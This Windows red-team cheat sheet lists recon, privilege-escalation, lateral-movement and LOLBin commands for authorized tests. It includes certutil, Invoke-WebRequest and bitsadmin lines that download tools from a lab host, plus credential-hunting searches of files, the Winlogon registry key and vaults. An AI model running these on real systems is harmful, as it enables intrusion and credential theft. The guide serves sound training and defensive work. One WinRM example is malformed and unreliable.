# Windows Red Team Commands

Commands a penetration tester uses on Windows during an **authorized** engagement or lab.
The goal is to understand what an attacker could see and do, then report it.

> Run these only in a lab or in an approved scope. Many of these actions are logged, which is
> exactly what the blue team needs to see.

Shells used below: **cmd** (`cmd.exe`) and **PowerShell** (`powershell.exe`).

---

## 1. Know where you are (situational awareness)

### `whoami /all`
- **What it does:** Shows your username, group memberships, security identifier (SID), and privileges.
- **Use case:** First command after getting a shell: "Who am I and what can I do?"
- **Example:**
  ```powershell
  whoami /all
  ```
- **Explain:** Look for groups like `BUILTIN\Administrators` and privileges like `SeImpersonatePrivilege`
  (a common escalation path). `Mandatory Label\High Mandatory Level` means an elevated process.

### `whoami /priv`
- **What it does:** Lists only the privileges your token holds, and whether each is enabled.
- **Example:**
  ```powershell
  whoami /priv
  ```
- **Explain:** `SeDebugPrivilege`, `SeBackupPrivilege`, `SeImpersonatePrivilege`, and `SeAssignPrimaryTokenPrivilege`
  are high-impact if enabled. Report them as findings.

### `systeminfo`
- **What it does:** OS version, build number, install date, hotfixes (patches), domain, and network cards.
- **Use case:** Match the OS build to known missing patches (for example with `Windows-Exploit-Suggester`).
- **Example:**
  ```powershell
  systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"Domain" /C:"Hotfix"
  ```
- **Explain:** `findstr /B` = match at line start, `/C:` = literal text to match. Filters the output.

### `hostname` and `echo %USERDOMAIN%`
- **What it does:** Shows machine name and the domain (or workgroup) it belongs to.
- **Example:**
  ```powershell
  echo %COMPUTERNAME% %USERDOMAIN%
  ```
- **Explain:** If `USERDOMAIN` is not the computer name, the host is domain-joined - AD recon is possible.

---

## 2. Users and groups

### `net user`
- **What it does:** Lists local user accounts.
- **Example:**
  ```powershell
  net user
  ```
- **Explain:** Look for enabled accounts you did not expect, or old service accounts.

### `net user <name> /domain`
- **What it does:** Shows details of a domain account (password policy, last logon, group memberships).
- **Example:**
  ```powershell
  net user svc_backup /domain
  ```
- **Explain:** Useful to see if a service account has a password that never expires.

### `net localgroup administrators`
- **What it does:** Lists members of the local Administrators group.
- **Use case:** Finding over-privileged users is a standard finding.
- **Example:**
  ```powershell
  net localgroup administrators
  ```
- **Explain:** Anyone unexpected here is a risk. Report it.

### `net group "Domain Admins" /domain`
- **What it does:** Lists Domain Admins (the highest AD privilege group).
- **Example:**
  ```powershell
  net group "Domain Admins" /domain
  ```
- **Explain:** Quotes are needed because the group name has a space.

### PowerShell: local users and group members
- **Example:**
  ```powershell
  Get-LocalUser | Select Name, Enabled, LastLogon
  Get-LocalGroupMember -Group "Administrators"
  ```
- **Explain:** `Select` picks columns. `LastLogon` shows if an account is actually used.

---

## 3. Network enumeration

### `ipconfig /all`
- **What it does:** Full network configuration: IPs, gateways, DNS servers, DHCP.
- **Example:**
  ```powershell
  ipconfig /all
  ```
- **Explain:** Multiple network cards (dual-homed hosts) can reach other networks. These are pivot points.

### `route print`
- **What it does:** Shows the routing table.
- **Example:**
  ```powershell
  route print
  ```
- **Explain:** Routes to internal ranges (e.g. `10.10.0.0`) show networks the box can reach.

### `netstat -ano`
- **What it does:** Connections and listening ports with PIDs.
- **Example:**
  ```powershell
  netstat -ano | findstr LISTENING
  ```
- **Explain:** Services listening only on 127.0.0.1 are reachable locally - often a pivot target.

### `arp -a`
- **What it does:** Devices recently seen on the local network.
- **Example:**
  ```powershell
  arp -a
  ```
- **Explain:** Lists neighbours that may be other targets in scope.

### Shares: `net view` and `Get-SmbShare`
- **Example:**
  ```powershell
  net view \\10.0.0.15
  Get-SmbShare
  ```
- **Explain:** Lists shared folders. Look for `C$`, `ADMIN$` (admin only) and custom shares that
  are readable by "Everyone".

---

## 4. Processes and services

### `tasklist /svc`
- **What it does:** Running processes and the services hosted in each process.
- **Example:**
  ```powershell
  tasklist /svc
  ```
- **Explain:** `svchost.exe` entries list the services inside it, so you can map services to processes.

### `Get-Process` and owner
- **Example:**
  ```powershell
  Get-CimInstance Win32_Process | Select Name, ProcessId, CommandLine
  ```
- **Explain:** `CommandLine` often reveals passwords or script paths passed on the command line.

### Services with unquoted paths (privilege escalation check)
- **Example:**
  ```powershell
  Get-CimInstance Win32_Service | Where-Object { $_.PathName -match ' ' -and $_.PathName -notmatch '^"' -and $_.PathName -notmatch '^C:\\Windows' } | Select-Object Name, PathName
  ```
- **Explain:** Services whose path has spaces and no quotes can sometimes be hijacked if a
  folder in the path is writable. Report the path and the permissions (`icacls "C:\path"`).

### Writable service binaries
- **Example:**
  ```powershell
  icacls "C:\Program Files\VulnApp\service.exe"
  ```
- **Explain:** `(F)` = full control, `(M)` = modify. If `Users` or `Everyone` has `(M)` or `(F)`, the
  service is a serious finding.

---

## 5. Scheduled tasks and registry checks (escalation)

### `schtasks /query /fo LIST /v`
- **What it does:** Lists all scheduled tasks with run-as user and command.
- **Example:**
  ```powershell
  schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"
  ```
- **Explain:** Tasks that run as SYSTEM with a writable script are an escalation path.

### AlwaysInstallElevated check (misconfiguration)
- **Example:** `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` and the same for `HKLM`
- **Explain:** If **both** are set to `1`, any user can install MSI packages as SYSTEM. This is a real,
  reportable misconfiguration.

### Stored credentials (read-only check)
- **Example:**
  ```powershell
  cmdkey /list
  ```
- **Explain:** Shows saved credentials for the current user. Report if saved domain admin creds exist.
  Do not record actual passwords in reports; redact them.

### Search for files with passwords
- **Example:**
  ```powershell
  findstr /si password *.txt *.xml *.config *.ini
  ```
- **Explain:** `/s` recurse subfolders, `/i` ignore case. Common source of leaked credentials in
  config files, scripts, and unattend files.

### `sc query` (service inventory without PowerShell)
- **What it does:** Lists Windows services known to the Service Control Manager and their current state.
- **Use case:** Quick service inventory on older hosts or in a restricted shell where PowerShell cmdlets aren't available.
- **Example:**
  ```powershell
  sc query state= all | findstr /i "SERVICE_NAME STATE"
  ```
- **Explain:** `state= all` (note the space after `=`, required by `sc.exe` syntax) includes stopped services too. Cross-check against `Get-CimInstance Win32_Service` (Section 4).

### `Get-ScheduledTask` (PowerShell-native task listing)
- **What it does:** Lists scheduled tasks as objects, including disabled ones if you drop the filter.
- **Example:**
  ```powershell
  Get-ScheduledTask | Where-Object {$_.State -ne 'Disabled'} | Select-Object TaskName, TaskPath, State
  ```
- **Explain:** Pair with `Get-ScheduledTaskInfo -TaskName <name>` for last/next run time, or expand `(Get-ScheduledTask -TaskName <name>).Actions.Execute` to see what the task actually runs.

### Registry autorun keys (Run / RunOnce)
- **What it does:** Lists programs configured to start automatically at logon, for both the machine and the current user.
- **Example:**
  ```powershell
  reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
  reg query "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"
  ```
- **Explain:** A Run key entry pointing at a path you can also write to is a persistence/escalation opportunity (same idea as the unquoted-service-path check above). Report the exact key, value name, and target path.

---

## 6. Active Directory recon (authorized domain environments)

### `nltest /dclist:corp.local`
- **What it does:** Lists the domain controllers for a domain.
- **Example:**
  ```powershell
  nltest /dclist:corp.local
  ```
- **Explain:** Domain controllers are the most sensitive hosts. Map them first.

### `nltest /domain_trusts`
- **Example:**
  ```powershell
  nltest /domain_trusts
  ```
- **Explain:** Lists trust relationships to other domains. Trusts can be an escalation path.

### PowerShell AD module (RSAT / Windows Server)
- **Example:**
  ```powershell
  Get-ADUser -Filter * -Properties PasswordNeverExpires, LastLogonDate | Select Name, PasswordNeverExpires, LastLogonDate
  ```
- **Explain:** Lists domain users, with a flag for passwords that never expire and last logon time.

### Kerberoasting candidates (SPN accounts) - read-only listing
- **Example:**
  ```powershell
  Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName | Select Name, ServicePrincipalName
  ```
- **Explain:** Accounts with an SPN are service accounts. Weak passwords on them are a common AD finding.
  Report the risk; do not request or crack tickets outside your approved scope.

### BloodHound (attack-path mapping, authorized use)
- **What it does:** Collects AD relationships with a collector (for example SharpHound) and shows
  shortest attack paths to Domain Admin on a graph.
- **Use case:** Blue and red teams both use it to find excessive permissions.
- **Example:**
  ```powershell
  SharpHound.exe -c All --zipfilename lab-bh.zip
  ```
- **Explain:** `-c All` collects all data types. Collection itself is noisy and logged; run only with
  approval.

### `net group "<name>" /domain` (any named domain group)
- **What it does:** Lists members of any domain group, not just the well-known ones like Domain Admins.
- **Example:**
  ```powershell
  net group "Help Desk" /domain
  ```
- **Explain:** Groups with delegated rights (password reset, workstation join, GPO edit) are often over-permissioned and rarely reviewed. Map every group with special rights, not just the obvious ones.

### `dsquery` (built into AD DS/AD LDS admin tools)
- **What it does:** Runs a raw LDAP-style search against Active Directory from the command line.
- **Example:**
  ```powershell
  dsquery user -name "svc_*" -limit 50
  dsquery computer -inactive 8
  ```
- **Explain:** `-inactive 8` finds computer accounts that haven't changed their password in 8 weeks — often decommissioned or forgotten machines, and easy targets because nobody is watching them.

### `Get-ADComputer` (RSAT)
- **What it does:** Lists domain-joined computer objects and their attributes.
- **Example:**
  ```powershell
  Get-ADComputer -Filter {OperatingSystem -like "*Server*"} -Properties OperatingSystem, LastLogonDate | Select Name, OperatingSystem, LastLogonDate
  ```
- **Explain:** Builds a server inventory and surfaces stale machines (old `LastLogonDate`) that may be unpatched or no longer monitored.

### `Get-ADGroupMember` (RSAT)
- **What it does:** Lists members of a specific AD group, optionally expanding nested groups.
- **Example:**
  ```powershell
  Get-ADGroupMember -Identity "Domain Admins" -Recursive | Select Name, SamAccountName
  ```
- **Explain:** `-Recursive` expands nested group membership to show every actual member, not just direct ones. Compare the resulting count against what the client expects that group to contain.

### PowerView-style enumeration (concept, not a run-this-now tool)
- **What it does:** A well-known community PowerShell module (PowerView, part of PowerSploit) wraps the same kind of AD queries above — users, groups, trusts, and especially ACLs — into faster, purpose-built cmdlets such as `Get-NetUser`, `Get-NetGroupMember`, and `Get-DomainTrust`.
- **Use case:** Teams reach for it to speed up manual AD enumeration, particularly ACL and trust mapping, which the native `Get-AD*` cmdlets handle poorly or not at all.
- **Explain:** Only run community offensive tooling that is explicitly in scope and approved — it is heavily signatured by EDR products. The native `Get-AD*` cmdlets above cover most of the same read-only recon without introducing a flagged binary to the environment.

---

## 7. Remote access and lateral movement (LAB ONLY unless authorized)

### WinRM / PowerShell remoting
- **Example:**
  ```powershell
  Enter-PSSession -ComputerName WS01
  ```
- **Explain:** Opens a remote PowerShell session. Requires WinRM enabled and permission. Blue team can
  detect it by Event ID 4648 and WinRM logs.

### Remote Desktop (RDP) check
- **Example:**
  ```powershell
  Test-NetConnection -ComputerName 10.0.0.20 -Port 3389
  ```
- **Explain:** Confirms RDP is reachable. Exposed RDP to the internet is a high-severity finding.

### PsExec (Sysinternals, LAB ONLY)
- **Example:**
  ```powershell
  PsExec64.exe \\WS01 -u lab\labadmin -p ******** cmd
  ```
- **Explain:** Runs a command on a remote host over SMB. Very noisy; service creation is logged (Event ID 7045).
  Use only in labs. Never type real passwords into a command you will save in notes.

### `Invoke-Command` (fan out to multiple remote hosts)
- **What it does:** Runs a script block on one or more remote computers over WinRM, non-interactively.
- **Example:**
  ```powershell
  Invoke-Command -ComputerName WS01,WS02 -ScriptBlock { whoami; hostname }
  ```
- **Explain:** Unlike `Enter-PSSession` (interactive, one host at a time), `Invoke-Command` is scriptable and can target many hosts in one call. Both require WinRM reachability and valid credentials, and both are logged on the target.

### WinRM port reconnaissance
- **What it does:** Confirms whether WinRM (used by PowerShell remoting) is reachable before attempting a session.
- **Example:**
  ```powershell
  Test-NetConnection -ComputerName 10.0.0.20 -Port 5985
  -Port 5986
  ```
- **Explain:** WinRM enabled broadly across a network increases lateral-movement risk. Note whether the listener is on HTTPS (5986, encrypted) or plain HTTP (5985).

### Execution policy — what it actually is
- **What it does:** `Get-ExecutionPolicy` shows PowerShell's current script-execution restriction level (`Restricted`, `AllSigned`, `RemoteSigned`, `Bypass`, etc.).
- **Example:**
  ```powershell
  Get-ExecutionPolicy -List
  ```
- **Explain:** Execution policy is a safety rail against *accidental* script execution, **not a security boundary** — it is trivially overridden per-process with `powershell.exe -ExecutionPolicy Bypass` or by never invoking a `.ps1` file at all (reading script text straight into memory instead). Never report reliance on execution policy alone as *the* vulnerability — report it only when paired with something it actually unlocked.

### AMSI and ETW — conceptual awareness
- **What it does:** AMSI (Antimalware Scan Interface) lets PowerShell and other apps hand script content — including content decoded or de-obfuscated in memory — to the installed AV engine before it runs. ETW (Event Tracing for Windows) is the OS-level tracing pipeline that PowerShell's own logging (see the [blue team guide](windows-blue-team.md)) and most EDR products read from.
- **Use case:** Understanding these exist explains why "just base64-encode it" rarely defeats a well-configured endpoint, and lets you write an accurate detection-gap finding instead of guessing at one.
- **Explain:** Weakening or bypassing AMSI/ETW is a well-documented, high-impact technique class — it is intentionally **out of scope for this cheat sheet**. Describe the concept and the risk in a report; leave any live bypass testing to a dedicated, explicitly authorized red-team/EDR-evasion engagement with its own rules of engagement.

---

## 8. File transfer and living-off-the-land binaries (LOLBins)

Living-off-the-land binaries are legitimate, Microsoft-signed tools already present on Windows that attackers repurpose instead of dropping custom malware — they are trusted, often allow-listed, and blend into normal admin activity.

| Binary | Legitimate purpose | Why defenders flag it |
|---|---|---|
| `certutil.exe` | Manage certificates, encode/decode | `-urlcache` can download files; `-decode` can decode base64 payloads |
| `bitsadmin.exe` | Background Intelligent Transfer Service for Windows Update | Can download/upload files persistently, surviving reboots |
| `mshta.exe` | Run HTML Application (`.hta`) files | Executes JScript/VBScript outside the browser sandbox |
| `regsvr32.exe` | Register/unregister COM DLLs | Can load a remote script via a documented `scrobj.dll` technique, bypassing some allow-lists |
| `rundll32.exe` | Run a function exported from a DLL | Common way to proxy-execute arbitrary code referenced by a DLL path |

### `certutil` download
- **Example:**
  ```powershell
  certutil -urlcache -split -f https://lab.local/tool.exe C:\Users\Public\tool.exe
  ```
- **Explain:** `-urlcache -split -f` downloads a file. Many EDR tools alert on this specific flag combination because it has no common legitimate use outside certificate management.

### PowerShell download
- **Example:**
  ```powershell
  Invoke-WebRequest -Uri https://lab.local/tool.exe -OutFile C:\Users\Public\tool.exe
  ```
- **Explain:** Built-in download cmdlet. Logged by PowerShell Script Block logging (Event ID 4104) — see the blue team guide's PowerShell logging section.

### SMB copy
- **Example:**
  ```powershell
  copy \\fileserver\share\tool.exe C:\Users\Public\
  ```
- **Explain:** Copies from a network share. Requires read permission on the share.

### `bitsadmin` transfer (awareness, lab-only example)
- **What it does:** Queues a background file transfer job via the BITS service.
- **Use case:** Understanding this exists explains why a BITS job (visible via `Get-BitsTransfer`) showing up during triage is suspicious.
- **Example:** `bitsadmin /transfer myJob /download /priority normal https://lab.local/tool.exe C:\Users\Public\tool.exe` (lab-only, approved scope)
- **Explain:** BITS jobs persist across reboots and run under the `BITS` service rather than the user's own process — a common persistence/evasion trick. Blue teams hunt this with `Get-BitsTransfer -AllUsers`.

### `regsvr32` and `rundll32` — why they matter (concept only)
- **What it does:** Both are designed to load code from a DLL (or a COM scriptlet, for `regsvr32`) already present on disk or referenced by path/URL.
- **Use case:** Attackers use them to "proxy execute" a payload through a trusted, signed Microsoft binary, which can evade allow-listing rules that only check the parent executable's identity.
- **Explain:** No working one-liner is included here on purpose. The defensible takeaway for a report is: flag any `regsvr32`/`rundll32` process whose arguments reference a URL, an unusual DLL path, or no visible DLL argument at all, and point to the detections in the [blue team guide](windows-blue-team.md) (Sysmon Event ID 1, command-line process auditing).

### `mshta` (concept only)
- **What it does:** Runs an `.hta` (HTML Application) file, which can contain script code executed with local-machine trust, outside the browser's usual sandboxing.
- **Use case:** Historically abused for phishing payloads and quick code execution since the binary is signed and present by default.
- **Explain:** Report any unexpected `mshta.exe` process with a remote URL argument or an unusual parent process (for example, launched from a mail client or straight after a browser download).

---

## 9. Credential and secrets hygiene checks (read-only recon)

These checks tell you **where** credentials might be sitting, without extracting or cracking anything. Treat every positive hit as a finding to report, not a password to use.

### `cmdkey /list`
- **What it does:** Lists credentials Windows has saved for the current user (RDP targets, network shares, some apps).
- **Example:**
  ```powershell
  cmdkey /list
  ```
- **Explain:** A saved RDP credential to a sensitive host is a reportable finding on its own. Never type real discovered passwords into your notes — describe the finding, redact the secret.

### `vaultcmd` (Credential Manager vaults)
- **What it does:** Enumerates Windows Credential Manager vaults and the credentials stored in a given vault.
- **Example:**
  ```powershell
  vaultcmd /list
  vaultcmd /listcreds:"Windows Credentials"
  ```
- **Explain:** Credential Manager backs browser-saved logins, some VPN clients, and mapped-drive credentials. Report the *existence and scope* of saved credentials, not their values.

### Where credentials typically live on Windows (map it, don't extract it)

| Location | What's there | Read-only check |
|---|---|---|
| LSASS process memory | Logon session secrets for interactive/network logons | *(do not touch — see note below)* |
| Credential Manager / DPAPI vaults | Saved app/RDP/network credentials | `cmdkey /list`, `vaultcmd /list` |
| Registry (SAM, LSA secrets) | Local account hashes, some service account secrets | Requires SYSTEM; report exposure, don't dump |
| Unattended/autologon config | Plaintext passwords sometimes left in deployment files | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |
| Scripts, configs, `.xml`/`.ini`/`.config` files | Hardcoded service/app credentials | `findstr /si password *.txt *.xml *.config *.ini` (Section 5) |
| Browser saved passwords | Site/app logins | Out of scope unless explicitly approved — treat as sensitive personal data |

### Credential dumping — why this guide only describes it conceptually
- **What it does (concept):** Tools in this category (most famously Mimikatz) read secrets out of the LSASS process's memory — cached password hashes, Kerberos tickets, and sometimes plaintext credentials from interactive logons.
- **Use case:** Red teams use this, in authorized engagements, to demonstrate real-world lateral-movement/escalation risk after gaining local admin.
- **Explain:** This cheat sheet intentionally does **not** include dumping-tool commands or a runnable one-liner. It is a heavily monitored, high-impact technique: LSASS access triggers Credential Guard / PPL protections where configured, and EDR products treat any non-standard handle to `lsass.exe` as a top-tier alert. If your engagement scope explicitly authorizes credential-access testing, use your team's standard, approved tooling under its own rules of engagement — and report the *outcome and exposure*, not a recipe. For the detection side, see the [blue team guide's Sysmon section](windows-blue-team.md) and watch for Sysmon Event ID 10 (`ProcessAccess`) targeting `lsass.exe`.

---

## 10. PowerShell fundamentals for offense

PowerShell is the primary post-exploitation toolkit on modern Windows because it ships by default and has deep access to the OS. The cmdlets below are the ones you will reach for constantly — all are "dual-use": completely legitimate for admins, and heavily watched by blue teams.

### `Get-Process`
- **What it does:** Lists running processes with basic resource usage.
- **Use case:** Fast situational awareness of what's running before digging into `Get-CimInstance Win32_Process` for full command lines (Section 4).
- **Example:**
  ```powershell
  Get-Process | Sort-Object CPU -Descending | Select-Object -First 15 Name, Id, CPU, Path
  ```
- **Explain:** `Sort-Object -Descending` surfaces the busiest processes first. `Path` shows the binary location — flag anything outside `System32`/`Program Files`.

### `Get-Service`
- **What it does:** Lists Windows services and their running state.
- **Example:**
  ```powershell
  Get-Service | Where-Object {$_.Status -eq 'Running'} | Select-Object Name, DisplayName, Status
  ```
- **Explain:** Cross-reference against `Get-CimInstance Win32_Service` (Section 4) when you also need the executable path — `Get-Service` alone doesn't show it.

### `Get-NetTCPConnection`
- **What it does:** PowerShell-native replacement for `netstat`, returning connection objects you can filter and pipe.
- **Example:**
  ```powershell
  Get-NetTCPConnection -State Established | Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort, OwningProcess
  ```
- **Explain:** Being objects (not text), the output pipes directly into `Get-Process -Id $_.OwningProcess` for one-liners that map ports straight to process names.

### `Get-LocalUser` / `Get-LocalGroupMember`
- **What it does:** Native PowerShell equivalents of `net user` / `net localgroup`, returning structured objects.
- **Example:**
  ```powershell
  Get-LocalUser | Select-Object Name, Enabled, PasswordRequired, LastLogon
  Get-LocalGroupMember -Group "Remote Desktop Users"
  ```
- **Explain:** Enabled accounts with `PasswordRequired: False` or no recent `LastLogon` are worth flagging. Check every privileged local group, not just Administrators.

### `Invoke-WebRequest`
- **What it does:** PowerShell's built-in HTTP client — can download files or just query an API/web endpoint.
- **Example:**
  ```powershell
  Invoke-WebRequest -Uri https://lab.local/api/status -UseBasicParsing | Select-Object -ExpandProperty Content
  ```
- **Explain:** `-UseBasicParsing` avoids a dependency on Internet Explorer's DOM parser (not installed on Server Core). When used to fetch tools instead, this is logged by Script Block Logging (Event 4104) — expect it to be seen.

### PowerShell remoting basics
- **What it does:** `Enter-PSSession` opens an interactive remote shell on one host; `Invoke-Command` (Section 7) runs a script block on one or many hosts non-interactively.
- **Example:**
  ```powershell
  Enter-PSSession -ComputerName WS01 -Credential (Get-Credential)
  ```
- **Explain:** Both ride on WinRM (ports 5985/5986). Every remoting session is independently logged on the target — see Event ID 4648 on the source host and the WinRM operational log on the target.

### Execution policy and AMSI/ETW
- **What it does:** See the detailed entries in Section 7 for execution policy bypass basics and conceptual AMSI/ETW awareness — both apply directly to how offensive PowerShell use is detected.
- **Explain:** Treat these as detection-context knowledge, not a how-to: report gaps you find, never ship a bypass recipe in client-facing notes.

---

## 11. Firewall and network service checks

### `netsh advfirewall show allprofiles`
- **What it does:** Classic (pre-PowerShell) way to show firewall profile state and default actions.
- **Example:**
  ```powershell
  netsh advfirewall show allprofiles
  ```
- **Explain:** Useful on older systems or restricted shells where `Get-NetFirewallProfile` isn't available. Check `State` and the default `Inbound`/`Outbound` actions for each profile.

### `Get-NetFirewallProfile`
- **What it does:** PowerShell-native view of the three firewall profiles (Domain, Private, Public).
- **Example:**
  ```powershell
  Get-NetFirewallProfile | Select-Object Name, Enabled, DefaultInboundAction, DefaultOutboundAction
  ```
- **Explain:** A profile with `Enabled: False` or `DefaultInboundAction: Allow` is a significant misconfiguration — report it with the profile name and the host's network context.

### RDP exposure check
- **What it does:** Confirms whether RDP (3389) is reachable from your current vantage point.
- **Example:**
  ```powershell
  Test-NetConnection -ComputerName 10.0.0.20 -Port 3389 -InformationLevel Detailed
  ```
- **Explain:** `-InformationLevel Detailed` adds route/interface info that helps explain *why* a host is or isn't reachable. RDP reachable from outside the intended network segment is a high-severity finding.

---

## 12. Patch and update level checks

### `wmic qfe list`
- **What it does:** Lists installed hotfixes (patches) via WMI's legacy command-line interface.
- **Example:**
  ```powershell
  wmic qfe list brief /format:table
  ```
- **Explain:** `wmic` is deprecated on newer Windows builds but still present on many estates. Cross-reference `HotFixID` values against known CVEs for the host's OS build.

### `Get-HotFix`
- **What it does:** PowerShell-native equivalent of `wmic qfe`.
- **Example:**
  ```powershell
  Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 20 HotFixID, Description, InstalledOn
  ```
- **Explain:** Sorting by `InstalledOn` descending quickly shows how long it's been since the host was last patched — a long gap is itself a finding, even before matching specific CVEs.

### Matching OS build to missing patches
- **What it does:** Combines `systeminfo` (Section 1) build/hotfix data with a vulnerability database to flag missing patches.
- **Example:** `systeminfo | findstr /B /C:"OS Version"`, then cross-reference the build number against your vulnerability feed or a tool such as `Windows-Exploit-Suggester` (run offline against the captured `systeminfo` output, in scope).
- **Explain:** Never run an exploit against production without explicit, written authorization for that specific host and technique — identify the gap, then report it for the client to patch.

---

## 13. WMI basics for recon

WMI (Windows Management Instrumentation) is the management/query layer behind many of the PowerShell cmdlets already used in this guide. `Get-CimInstance` is the modern interface to it; `wmic` and `Get-WmiObject` are older ones.

### `wmic` quick queries
- **What it does:** Legacy command-line WMI client, still present on most hosts for now.
- **Example:**
  ```powershell
  wmic process get Name,ProcessId,ParentProcessId,CommandLine /format:csv
  ```
- **Explain:** `/format:csv` makes the output easy to pipe into a parser or spreadsheet. `wmic` is deprecated — prefer `Get-CimInstance` where it's available.

### `Get-WmiObject` vs `Get-CimInstance`
- **What it does:** Both query WMI classes; `Get-CimInstance` is the newer cmdlet (uses WSMAN/CIM, works more cleanly over PowerShell remoting) and is the preferred choice today.
- **Example:**
  ```powershell
  Get-CimInstance -ClassName Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture, LastBootUpTime
  ```
- **Explain:** `LastBootUpTime` tells you uptime — a host that hasn't rebooted in months may be missing patches that require a restart to apply.

### Common recon classes
- **What it does:** A handful of WMI classes cover most recon needs: `Win32_ComputerSystem` (domain, model), `Win32_LogicalDisk` (drives/free space), `Win32_NetworkAdapterConfiguration` (detailed IP config), `Win32_UserAccount` (local/domain accounts visible to WMI).
- **Example:**
  ```powershell
  Get-CimInstance Win32_NetworkAdapterConfiguration -Filter "IPEnabled=True" | Select-Object Description, IPAddress, DefaultIPGateway
  ```
- **Explain:** `-Filter` runs server-side (faster than piping to `Where-Object` for large result sets). Useful for quickly mapping every active interface on a multi-homed host.

---

## 14. Reporting tips for red teamers

- Record the **command, time, host, user, and output** for each finding.
- Redact passwords and hashes in screenshots and notes.
- Map each finding to a fix: *"Remove the unquoted service path, quote the path, and restrict folder
  write permissions."*
- Rate severity with a standard (CVSS) and say how you confirmed it.

---

## 15. RDP and WinRM reconnaissance and abuse awareness

### Checking both RDP and WinRM in one pass
- **What it does:** Tests whether the two most common remote-administration protocols are reachable on a target, in a single script.
- **Use case:** Early in lateral-movement planning, before deciding whether to pursue RDP (interactive) or WinRM (scriptable) access.
- **Example:**
  ```powershell
  '3389','5985','5986' | ForEach-Object { Test-NetConnection -ComputerName 10.0.0.20 -Port $_ } | Select-Object ComputerName, RemotePort, TcpTestSucceeded
  ```
- **Explain:** Looping over ports in one command gives a quick side-by-side view of what's open, instead of three separate manual checks (see also the individual port checks in Section 7 and Section 11).

### `mstsc` (Remote Desktop Connection client) - basics
- **What it does:** Launches the built-in graphical RDP client to open an interactive desktop session.
- **Use case:** Once RDP is confirmed reachable (and you have valid credentials in scope), use it to validate access and see what it grants.
- **Example:**
  ```powershell
  mstsc /v:10.0.0.20
  ```
- **Explain:** `/v:` specifies the target. Add `/admin` to request the console session, or `/multimon` for multi-monitor. RDP logons are logged on the target as Event ID 4624 with Logon Type 10 - see the [blue team guide](windows-blue-team.md).

### `Enter-PSSession` with valid credentials (WinRM abuse awareness)
- **What it does:** Opens an interactive PowerShell session on a remote host over WinRM, authenticating with a supplied credential.
- **Use case:** Demonstrating that captured or discovered credentials grant remote code execution, once WinRM reachability is confirmed.
- **Example:**
  ```powershell
  Enter-PSSession -ComputerName WS01 -Credential (Get-Credential lab\labadmin)
  ```
- **Explain:** Requires the account to be a local admin (or explicitly granted WinRM access) on the target by default. Every session is logged - see Section 7 and the blue team guide's event-ID table.

### Network Level Authentication (NLA) - concept
- **What it does:** NLA requires a user to authenticate *before* a full RDP session is established, rather than presenting the login screen to anyone who connects first.
- **Use case:** Understanding NLA matters when assessing RDP exposure - a host without NLA lets an unauthenticated connection reach the logon screen (and any pre-auth vulnerabilities in it), while NLA cuts that off earlier.
- **Explain:** This is a defensive control, not an attacker tool - check its state the same way the [blue team guide](windows-blue-team.md) does, and report RDP endpoints where it's disabled.

---

## 16. Kerberos attack awareness (CONCEPTUAL ONLY)

### Kerberoasting - concept
- **What it does (concept):** Any authenticated domain user can request a Kerberos service ticket for any account with a Service Principal Name (SPN) - that's normal Kerberos behavior. The ticket is encrypted with the service account's password hash. An attacker requests tickets for every SPN account, takes them offline, and tries to crack the password hash without ever touching the domain controller again.
- **Use case:** Service accounts are a favorite target because they're often created once, given a long/complex-looking name, and then forgotten - with a password that's never rotated and sometimes weaker than it looks.
- **Explain:** This cheat sheet does not include a ticket-request/crack command - see [exploitation-frameworks.md](exploitation-frameworks.md) for the actual tool invocations under an authorized engagement. The read-only SPN listing in Section 6 (`Get-ADUser -Filter {ServicePrincipalName -ne "$null"}`) is as far as this guide goes without a dedicated Kerberos-attack tool.

### AS-REP Roasting - concept
- **What it does (concept):** Targets accounts that have "Do not require Kerberos preauthentication" enabled. For those accounts, anyone can request an authentication response without proving they know the password first, and that response is encrypted with the account's password hash - crackable offline, just like Kerberoasting.
- **Use case:** Rare but highly effective when found, because the account itself doesn't need to be compromised first - just discovered.
- **Explain:** Report any account with preauthentication disabled (`Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth` is a safe, read-only way to find them) as a finding on its own, even before attempting to roast it. Actual ticket capture belongs in [exploitation-frameworks.md](exploitation-frameworks.md), under scope.

### `klist` - listing cached Kerberos tickets (read-only diagnostic)
- **What it does:** Lists the Kerberos tickets currently cached in your own logon session.
- **Use case:** A legitimate, everyday diagnostic - confirming which service tickets you already hold, or troubleshooting a Kerberos authentication failure. Not an attack tool by itself.
- **Example:**
  ```powershell
  klist
  ```
- **Explain:** Shows ticket-granting tickets (TGTs) and service tickets with their encryption type and expiry. Attackers and admins both run this; it's the *requesting* of new tickets for cracking (Kerberoasting/AS-REP Roasting above) that is the actual technique, not viewing what you already have.

---

## 17. DCSync concept (CONCEPTUAL ONLY)

### DCSync - concept
- **What it does (concept):** DCSync abuses the legitimate Active Directory replication protocol. An account holding specific replication rights (`Replicating Directory Changes` and `Replicating Directory Changes All`) can ask a domain controller to "replicate" - i.e. hand over - any account's password hash, including `krbtgt`, without ever touching the DC's disk or running code on it.
- **Use case:** It is one of the most critical findings in an AD assessment because it requires no malware, no code execution on the DC, and is very hard to distinguish from normal domain-controller-to-domain-controller replication traffic.
- **Explain:** Obtaining the `krbtgt` hash via DCSync enables a Golden Ticket, meaning near-total, long-lived domain compromise. This cheat sheet does not include a run command for this - DCSync rights are exercised through dedicated, explicitly authorized tooling under its own rules of engagement (see [exploitation-frameworks.md](exploitation-frameworks.md), in scope). For detection, see the [blue team guide](windows-blue-team.md) and watch for Event ID 4662 (an operation performed on an object) carrying the replication-right GUIDs, alongside DC-to-DC traffic outside normal replication schedules.

---

## 18. Group Policy and LAPS enumeration

### `gpresult /r`
- **What it does:** Shows a summary of Group Policy Objects (GPOs) applied to the current computer and user, plus the security groups used to evaluate them.
